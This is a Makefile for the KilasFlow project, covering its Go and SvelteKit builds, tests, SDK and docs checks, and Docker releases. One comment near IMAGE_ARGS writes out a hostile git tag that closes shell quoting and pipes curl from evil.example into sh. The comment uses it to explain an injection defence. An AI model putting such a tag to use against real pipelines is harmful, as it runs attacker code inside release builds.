APP_NAME    := kilasflow
GO          := go
WEB_DIR     := web
SDK_DIR     := sdk
CHAT_DIR    := sdk-chat
DOCS_DIR    := docs
DIST_DIR    := internal/web/dist
BIN_DIR     := bin
# The registry spec `make sdk-verify-published` checks. Empty means
# @kilaslab/flow-sdk@<the version in sdk/package.json>.
SDK_SPEC    ?=
VERSION     ?= $(shell git describe --tags --always --dirty 2>/dev/null || echo "0.1.0-dev")
# Read from the environment for the reason IMAGE_ARGS is: a git ref name may
# contain a double quote, so `-ldflags="… -X main.version=$(VERSION)"` lets a
# crafted tag close the quoting and run a command during an ordinary build.
LDFLAGS     := -s -w -X main.version=$$KILASFLOW_VERSION
GO_BIN      := $(shell $(GO) env GOBIN 2>/dev/null)

# Published image coordinates. IMAGE is the product name rather than the
# repository name (k-flow) because it is what a consumer types in a `docker pull`;
# it stays overridable so a fork can publish into its own namespace without
# editing this file.
IMAGE          ?= ghcr.io/kilaslab/kilasflow
PLATFORMS      ?= linux/amd64,linux/arm64
REVISION       ?= $(shell git rev-parse HEAD 2>/dev/null || echo unknown)
SOURCE_URL     ?= https://github.com/kilaslab/kilas-flow

# Where `docker buildx --push` writes the digest of what it published. Under .tmp
# because `make clean` already removes it and .gitignore already covers it.
IMAGE_METADATA ?= .tmp/image-metadata.json

# One list shared by every image target. A locally built image and a published one
# come from the same Dockerfile and the same arguments, which is what makes
# reproducing a published image from a commit possible at all.
#
# The values are read from the environment rather than interpolated, and that is
# a security property rather than a style. VERSION reaches these recipes from
# `git describe --tags` or from a workflow's github.ref_name, and a git tag may
# legally contain a single quote — so `-t '$(VERSION)'` would let a tag named
#   v1.0.0'; curl evil.example/x | sh; '
# close the quote and run a command inside the release pipeline. Make puts a
# target-specific export straight into the child's environment without a shell
# ever parsing it, so the value below is data no matter what it contains.
IMAGE_ARGS  := --build-arg VERSION="$$KILASFLOW_VERSION" \
               --build-arg REVISION="$$KILASFLOW_REVISION" \
               --build-arg SOURCE="$$KILASFLOW_SOURCE"

# Every recipe that names an image or a version gets them this way.
#
# The capstone targets are deliberately NOT in this list. They export a
# commit-derived `KILASFLOW_VERSION` (`git describe --always`), and
# scripts/docker-tags.sh only ever publishes `vX.Y.Z`, `vX.Y` and `latest` — so
# inheriting the release coordinates made the default image under test
# `ghcr.io/kilaslab/kilasflow:<sha>`, a tag that can never be pulled. The
# capstone names its image itself: the published `latest` by default, whatever
# `KILASFLOW_CAPSTONE_IMAGE` says otherwise.
IMAGE_TARGETS := build docker docker-multiarch docker-release docker-sign smoke-docker-published
$(IMAGE_TARGETS): export KILASFLOW_IMAGE = $(IMAGE)
$(IMAGE_TARGETS): export KILASFLOW_VERSION = $(VERSION)
$(IMAGE_TARGETS): export KILASFLOW_REVISION = $(REVISION)
$(IMAGE_TARGETS): export KILASFLOW_SOURCE = $(SOURCE_URL)
$(IMAGE_TARGETS): export KILASFLOW_APP_NAME = $(APP_NAME)

ifeq ($(strip $(GO_BIN)),)
GO_BIN      := $(shell $(GO) env GOPATH 2>/dev/null)/bin
endif

# `go install` writes Air to GOBIN (or GOPATH/bin), which need not be on a
# developer's shell PATH. Keep the override for a system-managed Air binary.
AIR         ?= $(GO_BIN)/air

.DEFAULT_GOAL := help

.PHONY: help
help: ## Show this help
	@echo "KilasFlow development commands"
	@echo ""
	@grep -hE '^[a-zA-Z_-]+:.*?## ' $(MAKEFILE_LIST) \
		| awk 'BEGIN {FS = ":.*?## "}; {printf "  \033[36m%-14s\033[0m %s\n", $$1, $$2}'
	@echo ""
	@echo "Dev servers:  Go on :8080, Vite on :5173 (open :5173)"

.PHONY: setup
setup: ## Install all dependencies
	$(GO) mod download
	$(GO) install github.com/air-verse/air@v1.67.4
	cd $(WEB_DIR) && pnpm install

# Override when a port is taken by another project:
#   make dev KILASFLOW_WEB_PORT=5180
KILASFLOW_WEB_PORT ?= 5173
export KILASFLOW_WEB_PORT

# The API that workflows serve gets a host of its own in development, as it
# would in production: *.localhost reaches this machine with no DNS setup.
# Set it empty to serve the API at /endpoints/<handle> only.
DEV_ENDPOINTS_PUBLIC_URL ?= http://api.localhost:8080

.PHONY: dev
dev: ## Run backend and frontend with hot reload
	@echo "Go   -> http://127.0.0.1:8080"
	@echo "Vite -> http://127.0.0.1:$(KILASFLOW_WEB_PORT)   <- open this one"
	@echo "API  -> $(DEV_ENDPOINTS_PUBLIC_URL)   (the API your workflows serve)"
	@echo "A new database asks for an owner account first: open the setup link below."
	@trap 'kill 0' INT TERM EXIT; \
		KILASFLOW_SERVER_PUBLISHED_ON=127.0.0.1:$(KILASFLOW_WEB_PORT) KILASFLOW_ENDPOINTS_PUBLIC_URL=$(DEV_ENDPOINTS_PUBLIC_URL) $(MAKE) dev-api & api_pid=$$!; \
		$(MAKE) dev-web & web_pid=$$!; \
		(cd $(WEB_DIR) && pnpm generate:api:watch) & \
		while kill -0 "$$api_pid" 2>/dev/null && kill -0 "$$web_pid" 2>/dev/null; do sleep 1; done; \
		exit 1

.PHONY: dev-api
dev-api: ## Run the Go backend with Air
	$(AIR)

.PHONY: dev-web
dev-web: ## Run the SvelteKit dev server
	cd $(WEB_DIR) && pnpm dev

# The build owns DIST_DIR outright: everything under it is ignored by git, and
# the only committed file there is the .gitkeep recreated below. Nothing this
# target writes is tracked, which is what keeps `git describe --dirty` honest
# and the tree clean after a build.
.PHONY: build-web
build-web: ## Build the SPA into the Go embed directory
	cd $(WEB_DIR) && pnpm build
	rm -rf $(DIST_DIR)
	mkdir -p $(DIST_DIR)
	cp -R $(WEB_DIR)/build/. $(DIST_DIR)/
	@touch $(DIST_DIR)/.gitkeep

.PHONY: build
build: ## Build the production binary (run build-web first for the real SPA)
	CGO_ENABLED=0 $(GO) build \
		-trimpath \
		-ldflags="$(LDFLAGS)" \
		-o $(BIN_DIR)/$(APP_NAME) \
		./cmd/$(APP_NAME)
	@echo "built $(BIN_DIR)/$(APP_NAME) ($$KILASFLOW_VERSION)"

.PHONY: build-all
build-all: build-web build ## Full production build: SPA embedded in the binary

# A build must leave tracked files alone. The regression this guards is real and
# silent: a committed dist/index.html placeholder was overwritten by build-web,
# which made the tree dirty before `git describe --dirty` ran and stamped every
# binary, image and health response "-dirty" on a clean checkout. Untracked
# output (everything else under DIST_DIR) is ignored on purpose — that is what
# the frontend build is allowed to write.
#
# Runs build-all first, so it needs a tree that is already clean: commit before
# running it by hand. In CI that is the checkout.
.PHONY: build-clean-check
build-clean-check: build-all ## Fail if a build modifies a tracked file
	@test -z "$$(git status --porcelain --untracked-files=no)" || { \
		echo "build-clean-check: the build modified tracked files:" >&2; \
		git status --porcelain --untracked-files=no >&2; \
		exit 1; \
	}
	@echo "build-clean-check: no tracked file changed"

.PHONY: run
run: build ## Build and run the binary
	./$(BIN_DIR)/$(APP_NAME)

# The PostgreSQL-gated packages run against the one database named by
# KILASFLOW_TEST_POSTGRES_DSN, and internal/database's migration tests drop
# every KilasFlow table on entry. `go test ./...` runs packages in parallel by
# default, so one package's reset deletes another's schema mid-test — the
# failures read as "relation executions does not exist" in whichever test lost
# the race. A DSN therefore turns package parallelism off (see
# .pine/memory/persistence.md), and so does a MySQL or MariaDB one, whose
# tests change settings of the whole server; with no DSN every one of those tests skips and
# the default is kept.
#
# CGO_ENABLED=0, the same build as the production binary (see the build
# target): the landlock confinement tests only pass in a cgo-free build,
# because landlock must restrict every thread and a build with cgo cannot
# restrict the threads libc creates one by one — internal/jsworker logs those
# as "only partly confined", and its confinement tests refuse that verdict.
# `-race` needs cgo, so it cannot stay; nothing under test needs cgo (SQLite
# is modernc.org/sqlite, and the PostgreSQL and MySQL drivers are pure Go).
.PHONY: test
test: ## Run Go tests (cgo-free, like the production binary)
	CGO_ENABLED=0 $(GO) test ./... $(if $(KILASFLOW_TEST_POSTGRES_DSN)$(KILASFLOW_TEST_MYSQL_DSN)$(KILASFLOW_TEST_MARIADB_DSN),-p 1)

# The JavaScript engine is a module of its own (go.mod replaces goja with it), so
# `go test ./...` does not reach it. The conformance suite is downloaded once.
.PHONY: goja-test
goja-test: ## Test the JavaScript engine in third_party/goja, with the ECMAScript suite
	cd third_party/goja && { test -d testdata/test262/test || sh .tc39_test262_checkout.sh; }
	cd third_party/goja && $(GO) vet . && $(GO) test ./...
	cd third_party/goja && FAST=eager $(GO) test -count=1 .

# So is the Python interpreter. The audit reads all of its generated code for how far
# past its memory an access can reach.
.PHONY: python-test
python-test: ## Test the Python interpreter in third_party/go-python, and audit its memory accesses
	cd third_party/go-python && $(GO) vet . ./internal ./audit && $(GO) test ./... && $(GO) run ./audit
	CGO_ENABLED=0 $(GO) test -count=1 ./internal/pyrun ./internal/pysource
	CGO_ENABLED=0 $(GO) test -count=1 -run 'Python|ConfinedWorker' ./internal/jsworker ./cmd/kilasflow

.PHONY: web-test
web-test: ## Run the frontend test suite
	cd $(WEB_DIR) && pnpm test

.PHONY: sdk-check
sdk-check: ## Typecheck the host SDK
	cd $(SDK_DIR) && pnpm check

.PHONY: sdk-test
sdk-test: ## Run the host SDK test suite
	cd $(SDK_DIR) && pnpm test

# The SDK ships compiled `dist/`, so a type error that only `tsc -p
# tsconfig.build.json` reaches would otherwise surface at publish time.
.PHONY: sdk-build
sdk-build: ## Build the host SDK into sdk/dist
	cd $(SDK_DIR) && pnpm build

# The React, Vue and Svelte component wrappers (sdk-react/, sdk-vue/,
# sdk-svelte/) import the SDK through `link:../sdk`, so they need sdk/dist built
# first. They share one framework-neutral core file, carried byte for byte by
# every package so the components cannot drift; `wrappers-core-check` holds
# them to it.
.PHONY: wrappers-core-check
wrappers-core-check: ## Fail if the React, Vue and Svelte wrappers' shared core differs
	@cmp -s sdk-react/src/core.ts sdk-vue/src/core.ts || { echo "sdk-react/src/core.ts and sdk-vue/src/core.ts differ: edit one, copy it to the others"; exit 1; }
	@cmp -s sdk-react/src/core.ts sdk-svelte/src/core.ts || { echo "sdk-react/src/core.ts and sdk-svelte/src/core.ts differ: edit one, copy it to the others"; exit 1; }

.PHONY: wrappers-check
wrappers-check: wrappers-core-check ## Typecheck, test and build the React, Vue and Svelte wrappers (needs sdk/dist)
	$(MAKE) flow-react-check
	$(MAKE) flow-vue-check
	$(MAKE) flow-svelte-check

.PHONY: flow-react-check
flow-react-check: ## Typecheck, test and build @kilaslab/flow-react (needs sdk/dist)
	cd sdk-react && pnpm check && pnpm test && pnpm build

.PHONY: flow-vue-check
flow-vue-check: ## Typecheck, test and build @kilaslab/flow-vue (needs sdk/dist)
	cd sdk-vue && pnpm check && pnpm test && pnpm build

# `pnpm check` here is svelte-check (the components and the tests), and the
# build is svelte-package, which writes .svelte, .js and .d.ts into dist/.
.PHONY: flow-svelte-check
flow-svelte-check: ## Typecheck, test and build @kilaslab/flow-svelte (needs sdk/dist)
	cd sdk-svelte && pnpm check && pnpm test && pnpm build

# Each wrapper as a consumer receives it: pack it and the SDK, unpack both into
# a scratch project outside the repository, typecheck an import under
# bundler, node16 and nodenext, and import it at runtime. Offline: the
# framework is borrowed from the wrapper's own install. The Svelte package
# cannot be imported raw by Node, so its check compiles every shipped
# component with the consumer's svelte/compiler and runs svelte-check on a
# host component instead (and typechecks under bundler only; see the script).
.PHONY: flow-react-package-check
flow-react-package-check: ## Pack @kilaslab/flow-react and check the tarball as a consumer receives it (needs sdk/dist)
	node $(SDK_DIR)/scripts/check-wrapper-package.mjs flow-react

.PHONY: flow-vue-package-check
flow-vue-package-check: ## Pack @kilaslab/flow-vue and check the tarball as a consumer receives it (needs sdk/dist)
	node $(SDK_DIR)/scripts/check-wrapper-package.mjs flow-vue

.PHONY: flow-svelte-package-check
flow-svelte-package-check: ## Pack @kilaslab/flow-svelte and check the tarball as a consumer receives it (needs sdk/dist)
	node $(SDK_DIR)/scripts/check-wrapper-package.mjs flow-svelte

# The wrappers' release gates, one list each, run by a laptop and by the
# flow-react / flow-vue / flow-svelte jobs of the release workflow
# (release-workflow.test.mjs holds the two to the same order). Serial for the same reason as
# sdk-release-check: sdk-build removes sdk/dist before compiling it.
.PHONY: flow-react-release-check
flow-react-release-check: ## Run every gate a @kilaslab/flow-react release must pass (see sdk/RELEASING.md)
	$(MAKE) sdk-build
	$(MAKE) wrappers-core-check
	$(MAKE) flow-react-check
	$(MAKE) flow-react-package-check

.PHONY: flow-vue-release-check
flow-vue-release-check: ## Run every gate a @kilaslab/flow-vue release must pass (see sdk/RELEASING.md)
	$(MAKE) sdk-build
	$(MAKE) wrappers-core-check
	$(MAKE) flow-vue-check
	$(MAKE) flow-vue-package-check

.PHONY: flow-svelte-release-check
flow-svelte-release-check: ## Run every gate a @kilaslab/flow-svelte release must pass (see sdk/RELEASING.md)
	$(MAKE) sdk-build
	$(MAKE) wrappers-core-check
	$(MAKE) flow-svelte-check
	$(MAKE) flow-svelte-package-check

# The chat widget (@kilaslab/flow-chat, sdk-chat/) is a package and a set of
# files the binary serves at /chat-widget/v1/: the compiled modules are
# committed under internal/chatwidget/assets/v1 so a `go build` needs no Node.
# `chat-widget-build` rebuilds them; `chat-widget-check` fails when that copy
# differs from a fresh build, the way the generate-*-check targets do for
# theirs. Both need `pnpm install` in sdk-chat/.
.PHONY: chat-widget-build
chat-widget-build: ## Build the chat widget and sync its modules into internal/chatwidget/assets
	cd $(CHAT_DIR) && pnpm build && node scripts/sync-assets.mjs

.PHONY: chat-widget-test
chat-widget-test: ## Run the chat widget test suite
	cd $(CHAT_DIR) && pnpm test

.PHONY: chat-widget-check
chat-widget-check: ## Typecheck, test and build the chat widget; fail if the embedded copy is stale
	cd $(CHAT_DIR) && pnpm check && pnpm test && pnpm build && node scripts/sync-assets.mjs --check

# `SDK_VERSION` in sdk/src/version.ts mirrors `version` in sdk/package.json by
# contract (see docs/src/content/docs/reference/api-contract.md), and the
# manifest licence must stay Apache-2.0 to match the repository root LICENSE.
# Both are one-line node assertions rather than a script file because there is
# nothing to reuse: two reads, two comparisons, and a non-zero exit naming
# the fix. The SDK_VERSION match is extracted with a plain regex on purpose —
# importing the module would execute it, and this check must stay a read.
.PHONY: sdk-version-check
sdk-version-check: ## Fail if the SDK manifest disagrees with its version source
	node -e 'const fs=require("node:fs");const m=JSON.parse(fs.readFileSync("sdk/package.json","utf8"));const src=fs.readFileSync("sdk/src/version.ts","utf8");const v=(src.match(/export const SDK_VERSION\s*=\s*["\x27]([^"\x27]+)/)||[])[1];let ok=true;if(m.version!==v){console.error("sdk/package.json version ("+m.version+") != SDK_VERSION ("+v+"); bump both together");ok=false}if(m.license!=="Apache-2.0"){console.error("sdk/package.json license ("+m.license+") must be Apache-2.0 to match the repository LICENSE");ok=false}process.exit(ok?0:1)'

# The package as a consumer receives it: pack the tarball, install it into a
# scratch project outside the repository, typecheck it under `bundler`, `node16`
# and `nodenext`, and import all three subpaths at runtime. `sdk-check` cannot
# see this failure: it resolves with `bundler`, so a relative re-export that
# dropped its `.js` extension stays green there and fails every `node16`
# consumer with TS2835 — see the two traps in the ticket.
.PHONY: sdk-package-check
sdk-package-check: ## Pack the SDK and check the tarball as a consumer receives it
	cd $(SDK_DIR) && node scripts/check-package.mjs

# The example, run the way its README tells a consumer to run it: pack the SDK,
# copy examples/host-page into a scratch directory outside the repository,
# install the tarball there, start a stub KilasFlow and the example's own
# backend, and drive it over HTTP. The static route is probed with raw `..%2f`
# requests, which is the only way to see the traversal fetch would normalise.
.PHONY: sdk-example-check
sdk-example-check: ## Run the host-page example against the packed SDK
	cd $(SDK_DIR) && node scripts/check-example.mjs

# The documentation's code blocks, held to the product. On the fully verified
# pages (the embed quickstart, the SaaS playbook and the first workflow) every `js`/`ts`
# block is type-checked against the SDK's sources and every block copied from
# the reference host is compared with it; on every other hand-written page and
# in sdk/README.md each block must at least parse. The commands on those
# pages are run by e2e/tests/embed-quickstart.spec.ts, saas-playbook.spec.ts
# and first-workflow.spec.ts.
# Uses the SDK's own TypeScript, so it needs `pnpm install` in sdk/.
.PHONY: docs-snippets-check
docs-snippets-check: ## Type-check the docs' SDK snippets and compare quoted code with its source
	node $(DOCS_DIR)/scripts/check-snippets.mjs

# The registry half of the same check, for after a release.
# SDK_SPEC=@kilaslab/flow-sdk@X.Y.Z checks another version.
.PHONY: sdk-verify-published
sdk-verify-published: export KILASFLOW_SDK_SPEC = $(SDK_SPEC)
sdk-verify-published: ## Install @kilaslab/flow-sdk from npm and check it (needs a published release)
	cd $(SDK_DIR) && node scripts/check-package.mjs --registry "$$KILASFLOW_SDK_SPEC"

# One list, run by a laptop and by the release workflow, so the two cannot
# diverge. Serial on purpose: `sdk-build` removes `dist` before compiling, so a
# `-j` run that started the pack first would package a half-written tree.
.PHONY: sdk-release-check
sdk-release-check: ## Run every gate a release must pass (see sdk/RELEASING.md)
	$(MAKE) sdk-check
	$(MAKE) sdk-test
	$(MAKE) sdk-build
	$(MAKE) sdk-version-check
	$(MAKE) generate-types-check
	$(MAKE) sdk-package-check
	$(MAKE) sdk-example-check

# The documentation site. Like the SDK targets above, these assume `pnpm install`
# has already been run in the directory — `make setup` deliberately installs only
# web/, because that is the one a contributor needs to run the product, and
# making every Go change wait on three dependency trees would be a poor trade.
#
# docs/ is a third pnpm project and not part of the binary: nothing here is
# copied into $(DIST_DIR) or reached by a go:embed directive, which is the whole
# reason the site is a sibling of web/ rather than a route inside it.
.PHONY: docs
docs: ## Run the documentation site dev server
	cd $(DOCS_DIR) && pnpm dev

# Link validation runs on build only — `astro dev` does not do it — so this is
# the target CI calls. A broken internal link fails it exactly like a syntax
# error would, which is the point: a page renamed by a later change cannot
# quietly orphan a link to it.
#
# DOCS_SITE and DOCS_BASE are read by astro.config.mjs and left empty here. A
# local build then serves from the root, and the deployment sets them from the
# repository it is actually publishing to, so the subpath is never guessed.
.PHONY: docs-build
docs-build: ## Build the documentation site, validating internal links
	cd $(DOCS_DIR) && pnpm build

# orval loads web/tsconfig.json, which extends the generated $app/tsconfig
# (SvelteKit 3 writes it under node_modules; SvelteKit 2 wrote
# .svelte-kit/tsconfig.json). It does not exist until a sync, so on a fresh
# clone — and on every CI runner — the API generators die on the missing
# parent config before they ever reach the spec.
# `pnpm check` happens to sync as a side effect, which is why this only bites
# when the generators run on their own.
.PHONY: web-sync
web-sync:
	cd $(WEB_DIR) && pnpm exec svelte-kit sync

# Both generators boot a real binary via scripts/openapi-spec.mjs and read its
# OpenAPI document. The binary they build embeds whatever is in DIST_DIR, which
# a fresh clone leaves holding only its .gitkeep — the placeholder page the
# binary then serves comes from internal/web/placeholder, not from there.
#
# Make cannot express the `generate:api` spelling the package scripts use — a
# colon is Make's rule separator — so the targets are hyphenated.
.PHONY: generate-api
generate-api: web-sync ## Regenerate the web API client from a freshly built binary
	cd $(WEB_DIR) && pnpm generate:api

.PHONY: generate-api-check
generate-api-check: web-sync ## Fail if the committed web API client is stale
	cd $(WEB_DIR) && pnpm generate:api:check

.PHONY: generate-types
generate-types: ## Regenerate the SDK types from a freshly built binary
	cd $(SDK_DIR) && pnpm generate:types

.PHONY: generate-types-check
generate-types-check: ## Fail if the committed SDK types are stale
	cd $(SDK_DIR) && pnpm generate:types:check

# The public API reference is generated from the OpenAPI document of a real
# binary, not written by hand. Like the two targets above this one boots a
# server via scripts/openapi-spec.mjs. The committed pages live under docs/ but
# the script itself needs only node and go, so there is no pnpm step here.
.PHONY: generate-api-reference
generate-api-reference: ## Regenerate the docs API reference from a freshly built binary
	node scripts/generate-api-reference.mjs

.PHONY: generate-api-reference-check
generate-api-reference-check: ## Fail if the committed docs API reference is stale
	node scripts/generate-api-reference.mjs --check

# The embed permit table: which operations an embed session may call, per scope.
# It is exported from the Go gate that enforces it (internal/api/middleware's
# EmbedPermit, the decision EmbedAuth makes) by evaluating every operation of the
# OpenAPI document once per embed scope, and committed as
# scripts/embed-permits/embed-permits.json. The docs API reference reads that
# file instead of restating the rules, so a change to the gate that is not
# exported fails the check below, and an export that the reference has not
# rendered fails generate-api-reference-check. The operations come from an
# in-process server, so this needs the Go toolchain and nothing else.
.PHONY: generate-embed-permits
generate-embed-permits: ## Regenerate the embed permit table from the Go authority gate
	$(GO) run ./scripts/embed-permits

.PHONY: generate-embed-permits-check
generate-embed-permits-check: ## Fail if the committed embed permit table is stale
	$(GO) run ./scripts/embed-permits --check

# The host SDK's reference page is generated from the SDK's own source —
# sdk/package.json for the entry points and version, sdk/src for every export
# with the JSDoc that documents it. TypeDoc is not a dependency of any project
# in this repository, so this script does what the other generated references
# do instead: read the source of truth, emit committed Markdown, and fail the
# check below when the two disagree. Node only; no pnpm, no build.
.PHONY: generate-sdk-reference
generate-sdk-reference: ## Regenerate the docs' host SDK reference from sdk/src
	node scripts/generate-sdk-reference.mjs

.PHONY: generate-sdk-reference-check
generate-sdk-reference-check: ## Fail if the docs' host SDK reference is stale
	node scripts/generate-sdk-reference.mjs --check

# The node index, one page per node type under reference/nodes/ and the
# credential-type reference are generated from the catalogues a real binary
# serves — GET /api/v1/node-types and /api/v1/credential-types — plus the n8n
# mapping table read from internal/interop/n8n/n8n.go's source, so a node
# added, a parameter changed or a type re-scoped cannot leave the docs stating
# the old catalogue. Like generate-api-reference this boots a server via
# scripts/openapi-spec.mjs, so it needs go and node and nothing else.
.PHONY: generate-node-catalogue
generate-node-catalogue: ## Regenerate the docs' node pages and credential types from a freshly built binary
	node scripts/generate-node-catalogue.mjs

.PHONY: generate-node-catalogue-check
generate-node-catalogue-check: ## Fail if a docs node page or the credential types are stale, missing or extra
	node scripts/generate-node-catalogue.mjs --check

# The configuration reference and the example YAML are generated from the
# Config structs, not written by hand. Unlike the targets above this one needs
# no binary: it reads source and defaults only, so a struct change with no
# regenerated reference fails the check below.
.PHONY: generate-config-reference
generate-config-reference: ## Regenerate the configuration reference and config.example.yaml
	$(GO) run ./scripts/config-reference.go

.PHONY: generate-config-reference-check
generate-config-reference-check: ## Fail if the generated configuration files are stale
	$(GO) run ./scripts/config-reference.go --check

# skills/index.json is the bundle's index: rendered from the SKILL.md
# frontmatter, never hand-written, and refused when the bundle breaks one of its
# own rules. Like the configuration reference above it needs no binary.
.PHONY: generate-skills-index
generate-skills-index: ## Regenerate skills/index.json from the bundle frontmatter
	$(GO) run ./scripts/skills-index

.PHONY: generate-skills-index-check
generate-skills-index-check: ## Fail if skills/index.json is stale
	$(GO) run ./scripts/skills-index --check

# The router skill's compact command reference is the one part of the bundle that
# is a product fact rather than prose: it is rendered from the binary's own
# command tree (`kilasflow help --json`) by scripts/skills-command-reference, so
# the surface an agent reads in turn one cannot name a verb the binary does not
# implement. The generator builds and runs the CLI itself, so this needs the Go
# toolchain and nothing else.
.PHONY: generate-skills-command-reference
generate-skills-command-reference: ## Regenerate the router skill's command reference from the CLI's command tree
	$(GO) run ./scripts/skills-command-reference

.PHONY: generate-skills-command-reference-check
generate-skills-command-reference-check: ## Fail if the router skill's command reference is stale
	$(GO) run ./scripts/skills-command-reference --check

# The docs state facts about the product that a person cannot keep right by hand:
# how many node types a default install serves (concepts/node-registry.md),
# what each exit code means (reference/cli.md),
# how many credential types ship (concepts/credentials.md) and how many
# operations the HTTP API serves (reference/api-contract.md, counted from the
# handler registrations the OpenAPI document is generated from). Each is written
# between <!-- generated:... --> markers by scripts/docs-facts from the package
# that owns it (internal/shippedcatalogue, internal/cli, internal/credentials,
# internal/api/handlers), so a node added or an exit code changed moves the
# pages in the same change. Needs the Go toolchain and nothing else.
.PHONY: generate-docs-facts
generate-docs-facts: ## Regenerate the docs' exit-code tables, catalogue size, credential-type and API-operation counts
	$(GO) run ./scripts/docs-facts

.PHONY: generate-docs-facts-check
generate-docs-facts-check: ## Fail if the docs' exit-code tables, catalogue size or credential-type and API-operation counts are stale
	$(GO) run ./scripts/docs-facts --check

# The bundle's own gate, and the design's G5. Two halves, because the drift it
# guards has two shapes.
#
# The round trip is the half only a real binary can prove: an installation is
# written by the binary's own embedded bundle and read back by `skills check`,
# so a bundle that installs differently from the way it is checked — or a check
# that compares the wrong directory — fails here and nowhere else. It runs in a
# scratch directory outside the checkout, because a check against `.agents/skills`
# would report whatever a developer's last install left there.
#
# The test half is G1–G4, which are ordinary tests so they cannot be skipped by
# forgetting a target (design §5.7). They run here as well as in `go test ./...`
# because this target is the one command a review and a session run: a skill
# naming a verb the binary does not implement has to fail `make skills-check`,
# and `skills check` alone cannot see that — it compares bytes, and bytes that
# were written from the bundle always match it.
.PHONY: skills-check
skills-check: build ## Fail if the bundle has drifted from the product or an install disagrees with this binary
	$(GO) test -count=1 ./internal/skills/...
	@scratch=$$(mktemp -d) && trap 'rm -rf "$$scratch"' EXIT INT TERM; \
		./$(BIN_DIR)/$(APP_NAME) skills install --target "dir:$$scratch" >/dev/null && \
		./$(BIN_DIR)/$(APP_NAME) skills check --target "dir:$$scratch"

.PHONY: test-cover
test-cover: ## Run Go tests with a coverage report
	$(GO) test ./... -coverprofile=coverage.out
	$(GO) tool cover -func=coverage.out | tail -1

.PHONY: lint
lint: ## Vet Go code and typecheck the frontend
	$(GO) vet ./...
	$(GO) vet -tags=tla $(INTERLEAVED)
	@test -z "$$(gofmt -l . | grep -v '^$(WEB_DIR)/')" || \
		{ echo "gofmt needed:"; gofmt -l . | grep -v '^$(WEB_DIR)/'; exit 1; }
	cd $(WEB_DIR) && pnpm check
	cd $(WEB_DIR) && pnpm test

# Separate from lint because golangci-lint is not a module dependency: lint
# keeps working on a machine without it, and CI runs this gate through the
# golangci-lint action. The configuration is .golangci.yml; install the
# version CI pins with
#   go install github.com/golangci/golangci-lint/v2/cmd/golangci-lint@v2.14.0
.PHONY: lint-go
lint-go: ## Run golangci-lint over the Go code (needs golangci-lint v2.14.0)
	golangci-lint run ./...

# The scenarios are files that only the tag tla builds, so they are not in the
# server, and tla-go is run by version and is no module dependency. Not in CI: it
# takes minutes and Java, and says nothing new while those packages stay as they
# are. lint keeps the scenarios compiling.
TLA_GO ?= $(GO) run github.com/Alishahryar1/tla-go/cmd/tla-go@v0.16.0
INTERLEAVED = ./internal/consumer ./internal/engine ./internal/events ./internal/idleconn ./internal/runmemory
.PHONY: interleavings
interleavings: ## Try every order the goroutines of the scenarios can run in (needs Java and TLA2TOOLS_JAR)
	@for package in $(INTERLEAVED); do \
		echo "== $$package"; GOFLAGS=-tags=tla $(TLA_GO) check -timeout 5m $$package || exit 1; \
	done

# Known vulnerabilities in the Go code that the binary can actually reach:
# govulncheck reads the call graph, so a vulnerable module the code never
# calls does not fail it, and a vulnerable standard library does (fix that by
# raising the toolchain in go.mod). Like golangci-lint it is not a module
# dependency; install the version CI pins with
#   go install golang.org/x/vuln/cmd/govulncheck@v1.11.0
.PHONY: vulncheck
vulncheck: ## Report reachable known vulnerabilities in the Go code (needs govulncheck v1.11.0)
	govulncheck ./...

# osv-scanner looks the locked versions up in a database of known faults. Install it with
#   go install github.com/google/osv-scanner/v2/cmd/osv-scanner@v2.8.1
.PHONY: known-faults known-faults-all known-faults-images
known-faults: ## Fail on a locked dependency that ships with a fault a newer version fixes (needs osv-scanner v2.8.1)
	node --test scripts/known-faults.test.mjs
	node scripts/known-faults.mjs

known-faults-all: ## The same for development tools, docs and examples too
	node scripts/known-faults.mjs --all

known-faults-images: docker ## The same for the packages in the release image and the two that are built on it
	docker build -f Dockerfile.commands --build-arg KILASFLOW_IMAGE=$(APP_NAME):latest -t $(APP_NAME)-commands:faults .
	docker build -f Dockerfile.agent-runner --build-arg KILASFLOW_IMAGE=$(APP_NAME):latest -t $(APP_NAME)-agent-runner:faults .
	mkdir -p .tmp
	docker save -o .tmp/server.tar $(APP_NAME):latest
	docker save -o .tmp/commands.tar $(APP_NAME)-commands:faults
	docker save -o .tmp/agent-runner.tar $(APP_NAME)-agent-runner:faults
	failed=0; for image in server commands agent-runner; do \
		node scripts/known-faults.mjs --image .tmp/$$image.tar || failed=1; \
	done; exit $$failed

# People develop KilasFlow on macOS and Windows, and every other check runs on
# Linux: a file for the other systems that no longer fits the one beside it fails
# nowhere else.
.PHONY: build-elsewhere
build-elsewhere: ## Compile the binary for macOS and Windows
	CGO_ENABLED=0 GOOS=darwin GOARCH=arm64 $(GO) build -o /dev/null ./cmd/$(APP_NAME)
	CGO_ENABLED=0 GOOS=windows GOARCH=amd64 $(GO) build -o /dev/null ./cmd/$(APP_NAME)

.PHONY: tidy
tidy: ## Tidy go.mod
	$(GO) mod tidy

.PHONY: docker
docker: ## Build the Docker image for this machine's architecture
	docker build $(IMAGE_ARGS) \
		-t "$$KILASFLOW_APP_NAME:$$KILASFLOW_VERSION" \
		-t "$$KILASFLOW_APP_NAME:latest" .

# Cross-builds both published architectures and throws the result away. This is
# what a pull request runs: without it the arm64 path is first exercised while
# cutting a release, which is the worst possible moment to discover it broken.
# cacheonly rather than --load because a manifest list cannot be loaded into a
# local daemon, and rather than --push because a pull request must not publish.
.PHONY: docker-multiarch
docker-multiarch: ## Cross-build the image for every published architecture, publishing nothing
	docker buildx build --platform $(PLATFORMS) $(IMAGE_ARGS) --output type=cacheonly .

# The one command that publishes. VERSION must be a release tag: scripts/docker-tags.sh
# rejects anything else, so a `git describe` hash can never reach the registry as
# `latest`. SBOM and provenance are attached at the start because attestations are
# awkward to add once consumers have started trusting unattested images.
.PHONY: docker-release
docker-release: ## Build and push the multi-architecture image (VERSION must be a vX.Y.Z tag)
	@mkdir -p $(dir $(IMAGE_METADATA))
	docker buildx build \
		--platform $(PLATFORMS) \
		$(IMAGE_ARGS) \
		$$(sh scripts/docker-tags.sh) \
		--sbom=true \
		--provenance=mode=max \
		--metadata-file $(IMAGE_METADATA) \
		--push \
		.

# Separate from docker-release because signing needs an OIDC token that only a
# CI run has — folding it into the build would make the release target impossible
# to run by hand. Signs the digest rather than a tag: a tag can move between the
# push and the signature, and then the signature covers something else.
.PHONY: docker-sign
